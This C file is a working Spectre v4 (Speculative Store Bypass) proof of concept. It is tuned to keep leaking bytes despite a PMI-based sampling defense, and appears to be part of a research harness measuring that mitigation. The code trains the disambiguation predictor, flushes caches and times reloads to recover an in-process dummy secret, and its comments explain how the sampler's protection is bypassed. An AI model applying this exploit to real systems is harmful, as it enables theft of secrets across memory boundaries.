/* Spectre v4 / CVE-2018-3639 (Speculative Store Bypass), byte unit.
 *
 * Gadget from mmxsrup/CVE-2018-3639; our PMI-hardened version is tracked at
 * attack/repo/CVE-2018-3639/spectre.c (this file is that PoC wrapped in the
 * project's argv/JSON convention). A flushed pointer load leaves the
 * victim's store address in flight; the dependent load of memory_slot[0]
 * speculatively bypasses the address-unknown store, reads the stale pointer
 * (secret_key), and encodes secret byte * 4096 into probe[].
 *
 * Hardened for the PMI-armed core (pmu_sync_sampler, period 50,000):
 * every attack attempt is preceded by TRAIN_ITERS executions with the
 * store redirected to dummy_slot, so the same dependent load runs without
 * aliasing and re-trains the memory-disambiguation predictor to "no alias"
 * inside the current inter-PMI window. Without this the sampler's NMI
 * handler (fires every 50k cycles, dozens of loads/stores each) keeps the
 * predictor pinned to "alias" and the bypass rate collapses from ~16% to
 * ~0% (measured with diag_ssb.c in the CVE repo: 32 training iterations
 * restore ~95% on the armed core; 8 do not). The per-try scan rotates its
 * start line so all 256 candidates get equal post-attack exposure, and
 * classification stays plain hit counting: a PMI inside a timed reload
 * can only erase a hit, never invent one.
 *
 * Build at -O0 (the Makefile rule does): gcc at -O1+ can reorder or fold
 * the victim's store/dependent-load pair around the fence clobbers, which
 * deletes the speculative window.
 */
#include <stdio.h>
#include <stdint.h>
#include <x86intrin.h>
#include "poc.h"

#ifndef HIT_THRESHOLD
#define HIT_THRESHOLD 100
#endif

#define TRAIN_ITERS 32
#define MAX_TRIES 10000

unsigned char** memory_slot_ptr[256];
unsigned char* memory_slot[256];
unsigned char* dummy_slot[256];

/*                                  0123456789abcdef */
unsigned char secret_key[] = "PASSWORD_SPECTRE";
unsigned char public_key[] = "################";

uint8_t probe[256 * 4096];
volatile uint8_t tmp = 0;

void victim_function(size_t idx) {
	unsigned char **memory_slot_slow_ptr = *memory_slot_ptr;
	*memory_slot_slow_ptr = public_key;
	tmp = probe[(*memory_slot)[idx] * 4096];
}

static int read_byte(unsigned idx, unsigned tries) {
	int hits[256] = {0};
	unsigned int junk = 0;

	for (unsigned t = 0; t < tries; t++) {

		/* training: the store lands in dummy_slot, no alias */
		*memory_slot_ptr = dummy_slot;
		*memory_slot = public_key;

		for (int i = 0; i < 256; i++) {
			_mm_clflush(&probe[i * 4096]);
		}
		_mm_mfence();

		for (int k = 0; k < TRAIN_ITERS; k++) {
			_mm_clflush(memory_slot_ptr);
			_mm_mfence();
			/* touches only probe['#'], excluded from hits below */
			victim_function(idx);
		}

		/* attack: same shape as the upstream gadget */
		*memory_slot_ptr = memory_slot;
		*memory_slot = secret_key;
		_mm_clflush(memory_slot_ptr);
		_mm_mfence();

		victim_function(idx);

		for (int k = 0; k < 256; k++) {
			int i = (k + t) & 255;
			volatile uint8_t* addr = &probe[i * 4096];
			uint64_t time1 = __rdtscp(&junk);
			junk = *addr;
			uint64_t time2 = __rdtscp(&junk) - time1;

			if (time2 <= HIT_THRESHOLD && i != public_key[idx]) {
				hits[i]++; // cache hit
			}
		}
	}
	tmp ^= junk; // keep the timed loads observable

	int highest = -1;
	for (int i = 0; i < 256; i++) {
		if (highest < 0 || hits[highest] < hits[i]) {
			highest = i;
		}
	}
	if (hits[highest] == 0)
		return -1;	/* no sub-threshold evidence anywhere */
	return highest;
}

int main(int argc, char **argv) {
	for (size_t i = 0; i < sizeof(probe); ++i)
		probe[i] = 1;	/* fault in pages: no COW zero-page sharing */
	struct poc_options options = poc_parse(argc, argv, 4);
	unsigned n = options.attempts;
	if (n > sizeof(secret_key) - 1)
		n = sizeof(secret_key) - 1;
	/* --max-trials is the per-byte try budget; 10000 matches the upstream
	 * default and the other PoCs' sampler-budget reasoning. */
	if (options.max_trials > MAX_TRIES)
		options.max_trials = MAX_TRIES;
	struct poc_result result = poc_results(n, n);
	for (unsigned idx = 0; idx < n; idx++) {
		int b = read_byte(idx, options.max_trials);
		if (b < 0) {
			result.unresolved++;
			result.values[result.attempted++] = 0xff;
		} else {
			result.values[result.attempted++] = (unsigned char)b;
			if ((unsigned char)b == secret_key[idx])
				result.correct++;
		}
	}
	return poc_report("spectrev4", "byte", &result);
}
